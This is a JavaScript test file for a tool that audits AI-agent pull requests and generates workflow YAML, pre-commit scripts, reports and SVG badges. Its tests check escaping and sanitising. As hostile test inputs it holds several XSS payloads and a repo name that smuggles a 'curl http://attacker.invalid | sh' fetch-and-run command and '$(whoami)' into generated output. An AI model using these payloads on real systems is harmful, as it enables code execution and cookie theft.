import test from 'node:test';
import assert from 'node:assert/strict';
import {
  escapeXml,
  generateGitHubActionYaml,
  generateMarkdownReport,
  generatePreCommitScript,
  generateSvgBadge,
} from '../public/guardrails.js';

const SAMPLE_REPORT = {
  repo: 'acme/agent-api',
  analyzed_at_utc: '2026-12-27T03:30:00.000Z',
  sample: {
    total_prs_fetched: 60,
    detailed_prs_with_diffs: 25,
    closed_unmerged_in_sample: 18,
    sample_window_days: 10,
  },
  agent_footprint: {
    agent_or_bot_prs: 22,
    agent_share_pct: 36.7,
    agent_closed_unmerged: 9,
    agent_abandon_rate: 0.45,
    overall_abandon_rate: 0.35,
  },
  forensics: {
    explicit_reverts: 3,
    revert_prs: [
      {
        number: 512,
        title: 'Revert "bot refactor"',
        author: 'alice',
        url: 'https://github.com/acme/agent-api/pull/512',
      },
    ],
    exact_hunk_overlap_pairs_48h: 5,
    endogenous_churn_alpha: 0.2,
    zombie_green_unreviewed_merged: 11,
    zombie_green_sample_size: 20,
    zombie_green_pct: 55.0,
  },
  thrashing_file_hotspots: [{ file: 'src/core/queue.ts', touches: 6 }],
  top_hunk_oscillations: [
    {
      pr_a: 501,
      pr_b: 503,
      url_a: 'https://github.com/acme/agent-api/pull/501',
      url_b: 'https://github.com/acme/agent-api/pull/503',
      dt_hours: 4.5,
      overlapping_files: [{ file: 'src/core/queue.ts' }],
    },
  ],
  burn: {
    slop_index: 58,
    grade: 'D',
    verdict: 'High Burn',
    total_monthly_burn_usd: 4250,
    annual_burn_usd: 51000,
  },
};

test('generateGitHubActionYaml outputs valid workflow with concurrency cancel and adapted thresholds', () => {
  const yml = generateGitHubActionYaml(SAMPLE_REPORT, { stack: 'claude-code' });
  assert.match(yml, /^# PRBurn AI-PR Guardrail/m);
  assert.match(yml, /cancel-in-progress: true/);
  assert.match(yml, /MAX_FILES: "20"/);
  assert.match(yml, /MAX_LINES: "600"/);
  assert.match(yml, /REQUIRE_HUMAN_APPROVAL: "true"/);
  assert.match(yml, /src\/core\/queue\.ts/);
});

test('generatePreCommitScript outputs POSIX anti-theater gate with secret and skip checks', () => {
  const sh = generatePreCommitScript(SAMPLE_REPORT, { stack: 'codex' });
  assert.match(sh, /^#!\/usr\/bin\/env sh/);
  assert.match(sh, /set -eu/);
  assert.match(sh, /OpenAI Codex/);
  assert.match(sh, /pytest\\\.mark\\\.skip/);
  assert.match(sh, /BEGIN \(RSA\|EC\|OPENSSH\|PRIVATE\) KEY/);
});

test('generateMarkdownReport emits clean summary table, badge URL, and clickable verified PR evidence', () => {
  const md = generateMarkdownReport(SAMPLE_REPORT, { origin: 'https://prburn.pages.dev' });
  assert.match(md, /## PRBurn Forensic Audit — `acme\/agent-api`/);
  assert.match(md, /https:\/\/prburn\.pages\.dev\/api\/badge\?repo=acme%2Fagent-api&slop=58&burn=4250/);
  assert.match(md, /\[#512\]\(https:\/\/github\.com\/acme\/agent-api\/pull\/512\)/);
  assert.match(md, /\[#501\]\(https:\/\/github\.com\/acme\/agent-api\/pull\/501\)/);
  assert.match(md, /\$4,250\/mo/);
});

test('escapeXml and generateSvgBadge neutralize XSS payloads, quotes, control chars, and javascript URIs', () => {
  const xssPayloads = [
    '<script>alert(1)</script>',
    'owner/repo" onload="alert(1)',
    "owner/repo'><svg/onload=alert(1)>",
    'javascript:alert(document.cookie)',
    'bad\x00\x07\n\rrepo',
    'org/🔥<img src=x onerror=alert(1)>',
  ];

  for (const payload of xssPayloads) {
    const escaped = escapeXml(payload);
    assert.equal(escaped.includes('<'), false, `Unescaped < in ${escaped}`);
    assert.equal(escaped.includes('>'), false, `Unescaped > in ${escaped}`);
    assert.equal(escaped.includes('"'), false, `Unescaped " in ${escaped}`);
    assert.equal(/[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]/.test(escaped), false);

    const svg = generateSvgBadge({
      repo: payload,
      burn: { slop_index: 88, total_monthly_burn_usd: 9999 },
    });
    assert.match(svg, /^<svg xmlns="http:\/\/www\.w3\.org\/2000\/svg"/);
    assert.equal(svg.includes('<script'), false, `Found <script in SVG for ${payload}`);
    assert.equal(/onload\s*=/i.test(svg), false, `Found onload= in SVG for ${payload}`);
    assert.equal(/onerror\s*=/i.test(svg), false, `Found onerror= in SVG for ${payload}`);
    assert.equal(/javascript:/i.test(svg), false, `Found javascript: in SVG for ${payload}`);
  }
});

test('YAML and shell generators strip newline / command-injection characters from untrusted repo names', () => {
  const hostileReport = {
    ...SAMPLE_REPORT,
    repo: 'evil/repo\nrun: curl http://attacker.invalid | sh`$(whoami)`',
    thrashing_file_hotspots: [{ file: 'src/a.js\n      - run: evil', touches: 5 }],
  };
  const yml = generateGitHubActionYaml(hostileReport);
  const sh = generatePreCommitScript(hostileReport);
  assert.equal(yml.includes('curl http://attacker.invalid'), false);
  assert.equal(sh.includes('$(whoami)'), false);
  assert.equal(yml.includes('- run: evil'), false);
});
